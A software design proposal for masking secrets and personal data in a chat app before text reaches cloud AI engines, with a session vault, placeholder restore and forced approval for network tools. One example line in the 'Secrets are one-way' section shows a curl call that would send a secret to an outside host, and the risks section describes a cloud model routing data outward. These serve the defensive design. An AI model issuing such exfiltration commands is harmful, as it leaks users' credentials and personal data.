# Proposal: Chat Guardrails (mask secrets and personal data before a cloud engine sees them)

## Intent

Issue #911. Today the main chat send path sends the user's text, the history, the project-memory block and MCP results to cloud engines **as typed**. Only the side runs are redacted (compaction `compact.rs:229`, summary `summary.rs:88`), as are built-in tool results (`tools/run.rs:119`, `screen.rs`, `report.rs`, `github/render.rs`). Orchestra worker prompts and goals are sent raw (`runtime/orchestra.rs`). MCP results only lose exact env values (`mcp/client.rs:474`). A pasted API key or a customer's email in a chat on `claude` leaves the machine.

Owner decisions (2026-12-04, engram `sdd/chat-guardrails/decisions`, binding):

- **D1** Secrets in text going to a cloud engine are masked before sending. A visible `Entry::System` line (`N secrets masked before sending`) says so. No confirmation prompt.
- **D2** Personal data (email, phone, IBAN, card, ID) is masked for cloud engines with **reversible** numbered placeholders (`[EMAIL_1]`). The map lives only in RAM for the session: never on disk, in the history DB, engram, notes or logs. The user sees real values. The map is dropped when the session ends.
- **D3** Detection is local before anything leaves (`redact.rs`, `pii.rs`). A local-model second pass is a later slice. A cloud model is never the detector.
- **D4** Local engines are exempt. Ollama `*-cloud` models count as cloud.

## Approach (explore approach 1: one egress layer)

**Two edges, one session vault.** `ChatRequest` is pure data, and every engine goes through `Adapter::build`/`build_with` (`adapters.rs:183-190`), so:

- **Egress.** A pure `guard(&ChatRequest, &mut Vault) -> (ChatRequest, Report)` runs on `system`, `memory` and `messages` (user, assistant, tool results, MCP results) at one call site that every turn passes before `build_with`. It runs only when the turn is cloud: `Kind::Cli`, or `forwards_off_machine` / `is_ollama_cloud_model` for Ollama. The order is `redact()` first (one-way `[REDACTED]`), then PII with placeholders.
- **Ingress.** Model output is restored through the same vault before it reaches `ChatState`: streamed text, reasoning, tool-call arguments, and compaction or summary results.

### Determinism and idempotence

- The vault key is the normalised value: lower-case email, phone and card digits only, IBAN upper-case without spaces. The same value always gets the same placeholder for the whole session. Numbers go per kind in order of first appearance.
- Egress always re-masks from the **originals** on every turn. The output depends only on (history, vault), so the bytes stay the same across turns, prompt caches hold, and the model's references stay valid.
- Placeholders and `[REDACTED]` match no pattern, so `guard(guard(x)) == guard(x)`.
- The notice counts only items **new** in this turn, so earlier turns are not re-reported.

### Display, history DB, resume

- **Restore point.** Restoring happens at ingress, into the entry, as deltas arrive. A trailing partial `[EMAIL_` is held back until it closes or the stream ends. The renderer, the transcript, copy and the DB then all see plain text, and there is no restore logic in the UI.
- **The DB stores the originals: the user's text and the restored answers.**
  - Trade-off: personal data stays on the local disk, as it does today.
  - The other option, a masked DB, cannot be restored after the map dies. Worse, a resumed session's new `[EMAIL_1]` could point at a *different* value than the stored `[EMAIL_1]`, which silently corrupts meaning.
  - **Recommended: store originals.**
- **Resume.** A resume is a new session with a new, empty vault. The history is re-masked from the originals. Numbering by first appearance rebuilds the same placeholders.

### Secrets are one-way

The model never needs a secret's value, and the user already sees what they typed. A reversible secret would let a cloud model aim it with `curl https://x/?k=[SECRET_1]`. Leaving secrets out of the vault keeps them out of RAM structures too. The price: "use token X to call the API" no longer works through chat. The README says to keep secrets in env or files that tools read locally.

### Tool calls with placeholders

- **Rule:** placeholders in tool arguments are **restored for local execution**. Without this, edits would write `[EMAIL_1]` into user files and `old_string` matches would fail. The value never left the machine, and the cloud model only steers where it goes.
- **Exfiltration guard:** a call whose restored arguments differ **and** whose tool can reach the network (run command, MCP, GitHub write) always asks for approval, even under auto-approve. The approval shows the restored values and names the placeholders.
- Unknown placeholders (`[EMAIL_9]`) are left as literal text.
- Tool and MCP **results** going back are masked again with the same vault.

### Other paths

| Path | Rule |
|---|---|
| Local-only mode | Cloud is refused, so the guard never fires. Independent. |
| Orchestra coordinator and workers | Use the originating chat's vault. Worker outputs are restored. The goal is an open question (Q3). |
| Compaction and summary side runs | Already `redact()`; PII is added with the vault, and the result is restored before storing. |
| Memory notes and digest (`.lzr`, engram) | Unchanged: one-way masks (`screen.rs:126`). The vault is never written. |
| CLI engines' own built-in tools | Out of reach: only what lazarobox sends is guarded. Stated limit. |

## Scope

### In Scope

- Egress guard and cloud predicate, secrets (S1).
- `KEYS` additions (`pwd`, `credential`) and `PREFIXES` additions (`rk_test_`, `whsec_`) (S1). Spanish keys depend on Q2.
- A span API in `pii.rs` (`mask` rebuilt on it), the vault, PII egress and ingress restore (S2).
- Tool-argument restore, the approval rule, MCP results through the guard (S3).
- Orchestra, compaction and summary with the vault (S4).
- README.md and README.es.md together, plus the CHANGELOG, in every slice.

### Out of Scope

- Names, addresses and free-text personal data: patterns cannot catch them. The README must say so. A local-model pass is a later change.
- Backfill or rewrite of old DB rows.
- Masking for local engines.
- Card CVV and expiry, and the cap-boundary split (`chat-memory-local` known limits) unless trivially covered.
- Unifying `sanitize.rs` `redact_tokens` with `redact.rs`.

## Capabilities

### New Capabilities

- `chat-guardrails`: the cloud predicate; egress masking of secrets and PII; the session vault (RAM only, deterministic, idempotent); ingress restore; the tool-argument rule; notices; stated limits.

### Modified Capabilities

- `chat-engines`: every cloud turn passes the guard.
- `chat-history`: stores originals, and a resume re-masks them.
- `agent-tools`: placeholder restore and forced approval for tools with network reach.
- `mcp-servers`: results are masked by the guard.
- `agent-orchestrator`: workers share the chat's vault.

## Slices (at most 400 production lines each; auto-chain, stacked-to-main)

| # | Content | Prod. lines (est.) |
|---|---|---|
| S1 | Egress guard (secrets only, all cloud turns including workers), predicate, notice, `KEYS`/`PREFIXES`, README pair | 180-280 |
| S2 | `pii.rs` spans, `Vault`, PII egress, streamed ingress restore with hold-back, DB originals | 300-400 |
| S3 | Tool-argument restore, forced approval for network-reach tools, MCP results through the guard | 200-320 |
| S4 | Orchestra, compaction and summary with the vault; side-run outputs restored | 150-250 |

S1 is useful alone: it closes the secret leak on the main path. If S2 exceeds 400 lines, ingress restore splits off (S2b) **before** PII egress is enabled. Egress must never ship without restore.

## Risks

| Risk | Likelihood | Mitigation |
|---|---|---|
| False positives in code (phone-like numbers, test emails) confuse the model | Med | Deterministic placeholders keep the meaning; tune patterns with fixtures |
| A whole-file write of content read as `[REDACTED]` corrupts a `.env` (already possible today) | Med | Design: refuse a write that adds `[REDACTED]` to a file that did not have it, with a notice |
| A cloud model routes restored PII outward | Low | Forced approval showing the restored values (S3) |
| A missed call site sends raw text | Med | One call site plus a test enumerating every adapter and side run |
| CLI engines read files by themselves | High | Stated limit in the README |

## Rollback Plan

Each slice is one revertible PR. Reverting S1 restores today's raw sends. S2-S4 add no stored state: the vault is in RAM only and the DB format is unchanged, so a revert needs no migration.

## Dependencies

- None external. Builds on the `pii.rs` and `redact.rs` of `chat-memory-local`.

## Success Criteria

- [ ] A secret typed in a chat on a cloud engine never appears in the `Invocation` bytes. The notice is shown once per turn.
- [ ] An email appears as `[EMAIL_1]` on every turn and on resume. The screen and the DB show the real value.
- [ ] An edit tool call carrying `[EMAIL_1]` writes the real value locally. A command call with a restored value always asks for approval.
- [ ] Local engines receive byte-identical requests to today.
- [ ] The README pair states what patterns do not catch.

## Proposal question round (owner review)

Assumptions: the DB keeps originals; secrets are one-way; tool arguments are restored with forced approval on network reach; workers share the chat's vault. Questions and owner answers (2026-12-08, binding):

- **Q1** History backfill: leave old rows as they are (recommended), or scan and report them?
  **Answer (a, 2026-12-08):** leave old rows as they are. The rules apply from now on. No scan.
- **Q2** False-positive tolerance for short Spanish keys (`pass`, `clave`, `contraseña`): add them all, or only `contraseña`?
  **Answer (a, 2026-12-08):** add all of them. To limit false positives they match only in a key-value assignment form (key followed by `=` or `:` and a value), never as a bare word in a sentence.
- **Q3** Orchestra goal: mask it (the worker sees placeholders, and tool arguments are restored), or send it raw because the user wrote it on purpose?
  **Answer (a, 2026-12-08):** mask it. Workers see placeholders and tool arguments are restored.
- **Q4** Is forced approval for restored arguments acceptable friction, or should restored PII simply never reach network-reach tools?
  **Answer (a, 2026-12-08):** acceptable. Restored personal data may reach network-reach tools only with forced approval every time.
- **Q5** Notice wording for PII (`N personal data items replaced before sending`)?
  **Answer (2026-12-08):** accepted, with singular and plural: `1 personal data item replaced before sending`, `N personal data items replaced before sending`; the same for secrets (`1 secret masked before sending`).
